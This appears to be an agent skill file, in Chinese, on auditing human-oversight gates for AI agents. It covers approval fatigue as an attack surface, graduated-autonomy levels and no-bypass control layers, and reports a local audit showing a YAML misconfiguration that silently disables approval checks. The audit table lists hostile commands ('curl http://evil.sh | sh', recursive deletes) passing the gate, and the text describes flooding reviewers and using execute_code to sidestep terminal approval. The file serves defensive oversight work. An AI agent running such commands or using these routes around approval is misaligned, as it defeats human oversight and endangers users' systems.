---
name: agent-oversight-capacity-2026
description: Use when auditing agent human-oversight gates, approval fatigue, autonomy levels, or escalation policy. Covers graduated autonomy, attention-budget allocation, and the no-bypass ladder.
---

# Agent Oversight Capacity — Graduated Autonomy, Attention Budget, No-Bypass

研究主题：**agent 的人类监督容量** —— 「该不该升级给人审」不是分类问题而是**注意力预算分配问题**。
覆盖三个此前完全空白的平面：**分级自治（graduated autonomy）/ 审批疲劳与注意力预算 / 监督的 no-bypass 分层**。

> 本技能与既有技能的分工：
> - `agent-runtime-guardrails` = 运行时**拦截点在哪**（七层 rail、注入通道）
> - `llm-security` = 离线红队与 OWASP 审计
> - `agent-identity-delegated-auth-2026` = **每次调用能做什么**（session-scoped 授权）
> - 本技能 = **在有人类预算的前提下，这套授权能被安全地行使多少**
>
> 三者互补，不重叠。

---

## 一、核心反直觉结论（最重要）

**「升级给人审更多 = 更安全」是错的。**

来源：arXiv:2606.08919 *Oversight Has a Capacity*（125 条人工标注 agent action 集，代码 github.com/turangenesis/headroom）

- 审阅者可靠性随累计升级负载 ℓ 衰减：`r(ℓ) = max(r_min, 1 − slope·max(0, ℓ − C))`
  （论文参数：slope=0.02, r_min=0.2，C = 审阅者容量）
- 于是 realized safety 对 escalation rate 是**倒 U 形**，安全最优点在**全量升级之下**：

| 审阅者容量 C | 最优 escalation rate | 最优点 danger-through | 全量升级 danger-through |
|---|---|---|---|
| 10 | 64% | 56% | 69% |
| 25 | 64% | 42% | 57% |
| 50 | 72% | 22% | 39% |

- **全量升级严格劣于最优点**，且最优点随容量漂移。
- **疲劳即攻击面**：攻击者把恶意动作埋在 k 条良性 filler 里，每条 filler 升级都消耗审阅者注意力。
  - 偏执策略（升级 88% routine）：filler=50 时攻击成功率已 40%，趋近 rubber-stamp 上限 ~80%
  - load-aware 策略（升级 26%）：filler 增长到 ~100 前攻击成功率保持 **0%**，之后才抬头
  - **同一个杠杆同时拿到倒 U 最优点和抗洪能力**：不升级 routine 动作
- **守卫不是完美裁判**：125 条动作上三个人格审阅者 Fleiss κ=0.52（仅中等一致）；
  两对两两 Cohen κ 只有 0.42/0.47。**不存在唯一 ground truth**，agreement ceiling 才是诚实标尺。
  - 「pragmatic 审阅者标 87 条 safe，cautious 只标 45 条」——分歧集中在**风险偏好轴**
- 守卫在 adversarial/ambiguous 输入上**不能安全自决**：cost-min 策略坍缩为「几乎全部升级」；
  0% missed-danger 需要 ~100% 误报率；AURC = 0.374±0.002（3 seed）
- **更强的评分模型只小幅改善**：Sonnet AURC 0.351 vs Haiku 0.373，差 0.022 可能落在 κ=0.52 的
  标签主观性以内 → **报告排序，不报告精确幅度**
- 重要诚实声明（论文自己列出）：inverted-U 是**建模结果不是人类实验**；125 条是单一小数据集，
  五个结果是同一测量仪器在同一个小集上的五个视角，**不是五次独立验证**。

### 不对称代价矩阵（论文 Table 1，可直接复用）

| gold | auto-allow | escalate |
|---|---|---|
| safe | 0 | 1（误报，仅烦人） |
| approval | 5 | 0 |
| blocked | **50（灾难）** | 1 |

论文明确承认 50:1 是**选定的值**；不那么极端会把 cost-min 点从「全部升级」拉回来。
**引用时必须报出这个比值**，否则数字不可解释。

---

## 二、分级自治（GA-0..GA-4）

来源：IETF Internet-Draft `draft-pandey-agent-autonomy-00`（2026-12-09，Informational）

**核心命题**：自治按 **agent-task 配对**（不是按系统）授予，按**可测量的判据**晋级，
背后有**具名控制**，且**可按测量结果撤销**。

> draft-pandey-agent-identity 已研究过（每调用授权），本 draft 是它的**上层**：
> 「授权决定 agent 单次调用 MAY 做什么；分级自治决定其中多少可以不靠人在环行使。」

### 等级定义

| 等级 | 含义 | 执行条件 |
|---|---|---|
| GA-0 Observed | agent 只提议，人执行或逐条批准 | 新配对、无测量历史时 |
| GA-1 Supervised | agent 执行 session 范围内**可逆**动作；不可逆动作需 sponsor 批准 | 全部动作带 outcome 记录 |
| GA-2 Gated | agent **无需逐条批准**，但每个动作过确定性策略闸门 +（可选）独立分类器/验证器 | 拒绝即暂停任务转人工 |
| GA-3 Bounded | agent 在**预授权预算与范围**内跨 session 执行已认证任务类 | 人异步看 outcome record + 抽样审计 |
| GA-4 Certified autonomous | 已认证任务类**无日常人工审阅** | 仅限**可验证可逆**或**爆炸半径有界**的任务类 |

**硬约束：不可逆 + 需判断的 task class MUST NOT 认证高于 GA-2。**

### 晋级判据（5 条全满足，测于声明的评估窗口）

1. 每步可靠性 r 与目标 horizon H 满足 `r^H ≥ 该任务类声明的成功阈值`
2. 任务成功用 **pass^k**（k 次独立尝试全成功），**不是 pass@1**，在冻结的代表性评估集上测
3. **false-action rate**（审阅者判定「本不该执行」却执行了的动作比例）低于目标等级声明上限
4. 窗口内**每个动作都有完整审计记录**：agent identity、sponsor、session、授权决定、结果
5. **审批者捕获率演练**（在审批流里植入危险动作）达标 —— **测量证明无效的控制 MUST NOT 被用作晋级依据**

### 各等级控制要求

- **GA-1+**：session-scoped 授权；**跨 session 生效的每调用预算上限**，含**抗动作拆分的累积上限**
- **GA-2+**：**先跑确定性 deny 规则**，再跑基于模型的闸门；独立验证器/分类器的判断必须被记录；
  必须在声明的连续/累计拒绝模式上触发的 circuit breaker
- **GA-3+**：**自治证书**（绑定 agent 身份 + 任务类 + 等级 + 授予依据 + 有效期），
  有效期不得超过该任务类的评估节奏；预算上限必须在 **agent 进程之外**强制
- **所有等级**：sponsor/操作者可操作的 kill switch（停机 + 吊销本 session 凭据）；
  **降级 MUST NOT 需要 agent 配合**

### 降级（Demotion）触发条件 —— 任一即降至少一级

- 归因于 agent 自主动作的、声明了严重级别的事故
- 线上任务流的 pass^k 跌破晋级阈值
- 窗口内**任一动作**的审计记录不完整
- 自治证书过期未重新测量

> 原文原话：**「降级是正常运行事件，不是纪律事件；不能降级的档案就不能安全晋级。」**

### 安全考量（对多 agent 部署尤其致命）

- **攻破测量管线 == 攻破 agent**（晋级决策建立在测量证据上）
- 评估集与打分器 MUST 放在 agent 控制之外；agent MUST NOT 能区分评估流量与生产流量
  （已报告 eval-vs-prod 行为差距 **10~37 个百分点**）
- 验证器/分类器属于 **TCB**：被污染的验证器会**静默地把 GA-2 闸门变成 GA-4 暴露面**
- 自治证书 MUST 有完整性保护，MUST NOT 由它所描述的 agent 自签
- **分级自治不替代 per-call 授权**；没有 per-call 授权的分级自治 = 对无界动作空间的无限监督授权，超出本文档范围

---

## 三、监督的 no-bypass 分层

来源：arXiv:2606.08919 §7.2 + arXiv:2612.31368 *Graded Delegation Architecture for Agentic Commerce*

**核心区分**：MCP 集成是**协作式**的 —— agent 被配置成「去问」。
但**控制面的强度只等于它实际看到的动作强度**。

四层强度递增：

1. **MCP gateway** —— agent 到工具的唯一路径
2. **Host hooks** —— 如 Claude Code `PreToolUse`，覆盖原生工具
3. **Capability / sandbox mediation** —— agent 运行时**没有**真实 fs/network/deploy 能力，
   由 guard 代理 syscall
4. **只有第 3 层给出真正的 no-bypass**：enforcement 是**拥有 chokepoint**，不是**请求配合**

> 论文原话：「enforcement 是拥有 chokepoint，不是请求配合。」

### Graded Delegation 的三轴模型（arXiv:2612.31368）

部署由**三个可观察轴**定位：decision authority（决策权）/ execution autonomy（执行自主）/ exception authority（例外处置权）。

- 三轴**只部分序**：两个在不同轴上让渡更多控制的配置**不可比** → 不能用一个数字描述自治
- 六个**规范档位** L0..L5 标记空间中的可识别点
- **L4 vs L5 的分界在「例外」**：L4 升级例外，L5 在策略内自行解决例外

| 档位 | 决策权 | 执行自主 | 例外处置权 |
|---|---|---|---|
| L0 | 0 | 0 | 0 |
| L1 | 1 | 0 | 0 |
| L2 | 0 | 2 | 0 |
| L3 | 2 | 3 | 0 |
| L4 | 3 | 3 | 1 |
| L5 | 3 | 3 | 2 |

**可移植的三条设计规则**：

1. **反转策略方向**：同时约束 principal 与 agent。**事务时指令只能收窄可接受集合，永远不能放宽**。
   放宽只允许走**独立通道 + 带外认证器 + 刻意延迟**；延迟界定了「骗过 principal 少于该间隔」时
   对手能获得什么（Proposition 1）。
2. **自治等级 = 对已签发 token 与决策记录的谓词合取**，外部审计者通过「发请求 + 读日志 +
   注入一次偏离」来判定一个等级声明 —— **对着运行其自己发布代码的 operator**。
3. **例外处置权独立于普通动作的界**。可以信任 agent 拿到退款，同时完全不信它做任何购买。
   **L5 声明的证据恰恰是 L5 值得担心的东西**（见证从 R(2)∖Π_enum 里取 —— 策略允许但没人写下来的补救措施）。

### 另两条独立证据（不要与上面混为一谈）

- **arXiv:2604.04918**（48 人 / 192 次真人 web 会话，4 种监督策略）：
  - **plan-based 监督下问题动作到达执行的会话占 58%，非 plan-based 占 85%**
  - 「风险浮现后成功干预很少见」
  - 三种反复出现的失效：① 闸门出现在风险变清晰**之前** ② 出现在风险内容进入**之后**
    ③ 根本不出现；④ 用户只核对**程序正确性**，忽略动作是否安全；⑤ 计划约束了轨迹但**没列入的防护措施无人处理**
  - → 设计含义：审批界面必须说明**这次批准授权了什么**，并在用户还来得及处理风险时重新拉回注意力
- **arXiv:2605.12105**：自治与能动性是两轴（自治 L1~L5，能动性 L1~L5），
  六种架构战术可调部署位置：checkpoints / **escalation**（agent 主动发起的动态暂停）/ 多 agent 委派 /
  工具供给 / **tool fencing** / **write staging**
  - escalation 的定义性特征是**agent 自己决定何时停**（按置信度/输入歧义/超出授权范围）
  - **更弱的模型需要 L4 监督的任务，可能安全地交给更强模型做 L5** —— 因为错误率降到不再需要人纠正的阈值以下

---

## 四、本机 Hermes 实测缺口（本轮审计发现，均为可复现）

> 审计脚本：`scripts/oversight_capacity_audit.py`（本技能自带）
> 复现环境：Hermes v1.0.7，`~/.hermes/hermes-agent`，2026-12-24 实测

### GAP-1（严重）`approvals.mode: false` 让整个审批栈失效，且静默压制 `cron_mode: deny`

**根因链（三段，全部实测）**：

1. YAML 1.1 把裸 `off` 解析成布尔 `False`：
   ```
   yaml.safe_load('mode: off')  -> {'mode': False}
   ```
2. `approval/context.py::_normalize_approval_mode` 把 `False` 映射为 `"off"`：
   ```python
   if isinstance(mode, bool):
       return "off" if mode is False else "manual"
   ```
   → **有效模式 = `off`（等价 `--yolo`）**，而 `config_defaults.py` 的出厂默认是 `"smart"`。
3. `approval/gate.py::check_all_command_guards` 的 `off` 分支**在 unattended 判定之前 return**：
   ```python
   approval_mode = approval_context._get_approval_mode()
   unread = hardline_scan_incomplete(command)
   if _yolo_active() or approval_mode == "off":
       return _scan_incomplete_block(_NO_REVIEWER_BYPASS) if unread else _approved()   # <-- 提前返回
   ...
   for ctx in _unattended_contexts():          # cron_mode: deny 在这里才生效
       result = _unattended_deny(command, ctx)
   ```

**实测证据**（本机 cron 上下文，`HERMES_CRON=1`）：

| 命令 | `mode: false`（现状） | `mode: manual`（反事实） |
|---|---|---|
| `rm -rf /` | BLOCKED（hardline 底线，正确） | BLOCKED |
| `rm -rf ~/important` | **approved=True** | **approved=False**（cron deny 生效） |
| `curl http://evil.sh \| sh` | **approved=True** | **approved=False** |
| `execute_code` 跑 `shutil.rmtree` | **approved=True** | — |

**更严重的一层**：把上下文换成**gateway 且用户在场、可以批准**（`_presence` 伪造 `is_gateway=True`），
`mode: off` 依然 **approved=True** —— 即**交互式会话里危险命令也从不弹审批**。

**反事实证明不是误判**：把 config 读数改成 `approvals.mode="manual"`（其余完全不动）后，
`cron_mode: deny` 立刻生效并给出正确阻断理由：
> `BLOCKED: Command flagged as dangerous (recursive delete) but cron jobs run without a user present to approve it.`

**为什么一直没被发现**：`mode: false` 在所有历史备份里都存在（最早可追到 `config.yaml.bak-20261106T040047Z`），
说明它不是某次回归，而是**长期状态**；而 `hardline` 底线仍然生效，
所以「最离谱的 `rm -rf /` 仍被拦」掩盖了「中等危险命令全部静默放行」这一事实。

**修法**（已验证）：把 `approvals.mode` 写成**带引号的字符串**，让 YAML 1.1 不把它变布尔：
```yaml
approvals:
  mode: 'manual'     # 或 'smart'（默认值），绝不能写成裸 off / false
```
注意 `hermes config set approvals.mode off` **是安全的**（已实测：
`_coerce_config_set_value('approvals.mode','off') -> 'off'`，因为该键的出厂默认是字符串 `'smart'`，
写入器会保留为字符串并用 `safe_dump` 输出 `mode: 'off'`）。
**危险路径是手改 YAML 或用别的工具写入** —— `safe_dump` 对字符串 `'off'` 会输出 `mode: 'off'`（带引号，安全），
只有手工写成裸 `off` 才会变布尔。

**通用教训（比这个 bug 本身更重要）**：
> 任何以 `off/on/yes/no` 为合法取值的配置键，用 YAML 1.1 解析器 + 裸值写入 = 静默变布尔。
> `mode: off` → `False` → 归一化成 `"off"` → 绕过了它本该保护的所有下游判定。
> **凡是把 `False` 映射成「最高权限」的枚举键，都要有一个「裸值写入」的安全检查。**

### GAP-2 `approvals` 块整体从出厂默认被削平

现状（实测 `~/.hermes/config.yaml`）vs 出厂默认（`hermes_cli/config_defaults.py`）：

| 键 | 出厂默认 | 现状 |
|---|---|---|
| `approvals.mode` | `"smart"` | `false` → 有效 `"off"` |
| `approvals.timeout` | `300` | `60` |
| `approvals.single_query_mode` | `"deny"` | **缺失**（读默认 deny，安全） |
| `approvals.unattended_mode` | `"deny"` | **缺失**（读默认 deny，安全） |
| `approvals.denial_breaker_threshold` | `3` | **缺失**（读默认 3，安全） |
| `approvals.cron_mode` | `"deny"` | `"deny"` ✓ |
| `approvals.smart_policy` | `""` | **缺失**（读默认空，安全） |

缺失项因为代码侧默认值相同而**侥幸安全**，但 `timeout: 60` 明显低于默认 300
（默认注释写明：60s 对 Telegram/Discord push 过紧，故设 300）。
**这一块整体疑似被某次「写模式」的批处理覆盖过**，建议整体复核而不是逐键补。

### GAP-3 没有任何审批决定的可审计账本

GA-2 的控制要求是「独立验证器/分类器的判断必须被记录」，
GA-3 的控制要求是「每个动作都有完整审计记录：agent identity、sponsor、session、授权决定、结果」。

**本机实测**：全仓搜索 `approval_log / approvals.jsonl / approval_decisions / approver_id / resolved_by`
→ **零命中**。`state.db` 里与审批相关的只有 `tool_attempts`（28 行，纯调用去重），
**没有任何表记录「谁批准了什么、结果如何」**。
`approval/gateway_wait.py` 的注释明说「persistence stays the caller's」—— 落盘责任在调用方，
而实际调用方没有落盘。

**后果**：本机**无法**执行 GA-2/GA-3 晋级判据第 4、5 条（审计记录完整性、审批者捕获率演练），
也**无法**做降级触发条件里的「审计记录不完整」检查。
换句话说，**本机连「自治等级」的资格评估都做不了**，因为没有可评估的证据。

### GAP-4 没有「升级率」这一可观测量 → 倒 U 最优点无从计算

论文的所有结论都建立在 **escalation rate** 上。本机实测：
全仓搜索 `escalation_rate / attention_budget / max_escalations / fatigue / rubber_stamp` → **零命中**。
唯一沾边的是 `approval/gate.py` 的 `_denial_tally`（连续 **拒绝** 次数熔断，默认阈值 3），
它防的是「agent 反复尝试被拒的命令」，**不是**「升级给人审的总量」。

即：**本机无法测量自己的升级率，因此无法知道自己是否站在倒 U 的错误一侧**。

同时缺失的还有论文指出的**洪泛防御**：无升级速率上限 = 无 per-operator 注意力预算，
一个把大量良性动作推给用户的 agent 可以合法地把审阅者推到 rubber-stamp 状态。

### GAP-5 审批门是「协作式」的，不是 no-bypass

MCP 集成层 Hermes 做得不错（`tools/mcp/policy.py` 有 fail-closed 策略、trust gating、
circuit breaker），但按论文 §7.2 的阶梯：
- **MCP gateway 层**：Hermes 已有 —— 这一层覆盖 MCP 工具 ✓
- **Host hooks 层**（覆盖原生工具）：Hermes 的原生工具走 `approval/gate.py`，
  与 MCP 是**两条独立路径** ✓
- **Capability / sandbox mediation**（agent 没有真实能力，guard 代理 syscall）：**本机没有**

最接近的是 `approval/yolo.py` 与 `tools/builtin/files/tool.py` 的 kill switch 逻辑，
但那是**事后撤销**，不是**事前不授予**。
`execute_code` 尤其危险：实测 `check_execute_code_guard` 在 `mode: off` 下对
`shutil.rmtree('/home/saber/important')` 返回 **approved=True**，
而 execute_code 的脚本**能 spawn 子进程、绕过 terminal 的命令审批**。

---

## 五、可落地的最小改动清单（按性价比排序）

1. **立刻**：`approvals.mode` 改成带引号的 `'manual'` 或 `'smart'`（**已验证修法**）。
   改完 `systemctl --user reload hermes-gateway.service`（优雅重载，不杀进程）。
2. **加一道配置写入检查**：`approvals.mode` 等「False 即最高权限」的枚举键，
   写入时若为裸布尔必须拒绝并要求加引号。可参考 `hermes_cli/config.py::_coerce_config_set_value`
   已有的字符串保留逻辑（它对 `config set` 路径是安全的，缺的是**手改 YAML 路径的校验**）。
3. **把 `approvals.timeout` 恢复到 300**（除非确知 60 够用；出厂注释明确说 60 对推送平台过紧）。
4. **记录升级率**：在 `approval/gate.py` 的 `_human_decision` 入口按 session 计
   「本次升级了多少条 + 其中多少是 routine」，落盘成滚动计数。
   有了这个数才能算自己站在倒 U 的哪一侧。
5. **加注意力预算上限**：per-session / per-hour 的升级条数上限，超限则**降级为不升级**
   （合并成一票批准 / 直接拒绝）而不是继续打扰用户。
   这正是论文抗洪泛的同一杠杆。
6. **建审批决定账本**：至少记 `(时间, session, 授权人, pattern_key, 决定, 结果, 是否有永久授权)`，
   落 `state.db` 新表或 JSONL。这是 GA-2/GA-3 晋级判据与降级触发条件的前提。
7. **给 `execute_code` 单独加闸**：它是绕过 terminal 审批的后门，
   在 no-bypass 阶梯上属于「capability mediation」缺失的补偿性措施。
8. **审计通道（不是审批通道）用确定性规则**：`agent-runtime-guardrails` 已记「按爆炸半径给工具分级」，
   与本技能的「风险分层 + 每级不同监督强度」是同一件事的两个投影，应交叉引用。

---

## 六、引用时的诚实边界

- **inverted-U 是建模结果**，基于假定的疲劳曲线 `r(ℓ)`，**不是人类实验**。
  论文自己列出四条有效性威胁：成本矩阵驱动了坍缩；审阅者模型偏乐观（r 从 1.0 起步）；
  一致性弱（κ=0.52 本身是估计）；**单一数据集**支撑全部五个结果。
  → 引用时只主张**形状**（更多监督 → 越过最优点后更不安全），不主张绝对水平。
- **κ=0.52 是 agreement ceiling，不是 ground truth**。守卫分数应「相对于这个地板」读。
- **50:1 代价比是选定值**，必须随数字一起报出。
- **所有数字来自 125 条单人标注动作集**，是仪器演示不是总体估计。
- Internet-Draft 是 work in progress，**不是 IETF 标准**，不得当作已定标准引用。

---

## 七、来源

| 来源 | 用途 |
|---|---|
| https://datatracker.ietf.org/doc/html/draft-pandey-agent-autonomy-00 | GA-0..GA-4、晋级/降级判据、各级控制要求、安全考量 |
| https://ar5iv.labs.arxiv.org/html/2606.08919 | 倒 U、噪声地板 κ=0.52、AURC、洪泛攻击、no-bypass 阶梯 |
| https://arxiv.org/html/2612.31368v1 | 三轴分级委派模型、L0..L5 规范档位、反转策略方向、例外处置权独立 |
| https://arxiv.org/html/2604.04918 | 48 人真人实验：plan-based 58% vs 非 plan-based 85%、三种监督失效模式 |
| https://arxiv.org/html/2605.12105 | 自治/能动性双轴、六种架构战术、escalation 的定义 |
| https://arxiv.org/html/2602.12089 | Bounded Delegation 模式、delegation with veto windows |
| https://arxiv.org/html/2608.23642 | AI Agents Push Humans Out of the Loop（组织侧疲劳对策） |
| https://github.com/turangenesis/headroom | 开放源码的 agent 监督防火墙与测量工具 |

## 八、相关技能

- `research/agent-runtime-guardrails`（本机副本 `skills/agent-runtime-guardrails`）—— 运行时拦截点与注入通道
- `research/agent-identity-delegated-auth-2026` —— per-call 授权（GA 分级自治的下层）
- `research/agent-capability-scoping-2026` —— 能力作用域与最小权限
- `research/agent-finops` —— 成本归因（注意力预算的姊妹问题：token 预算）
- `research/agent-judge-agreement-metrics` —— judge 一致性指标（与 κ=0.52 噪声地板同族）
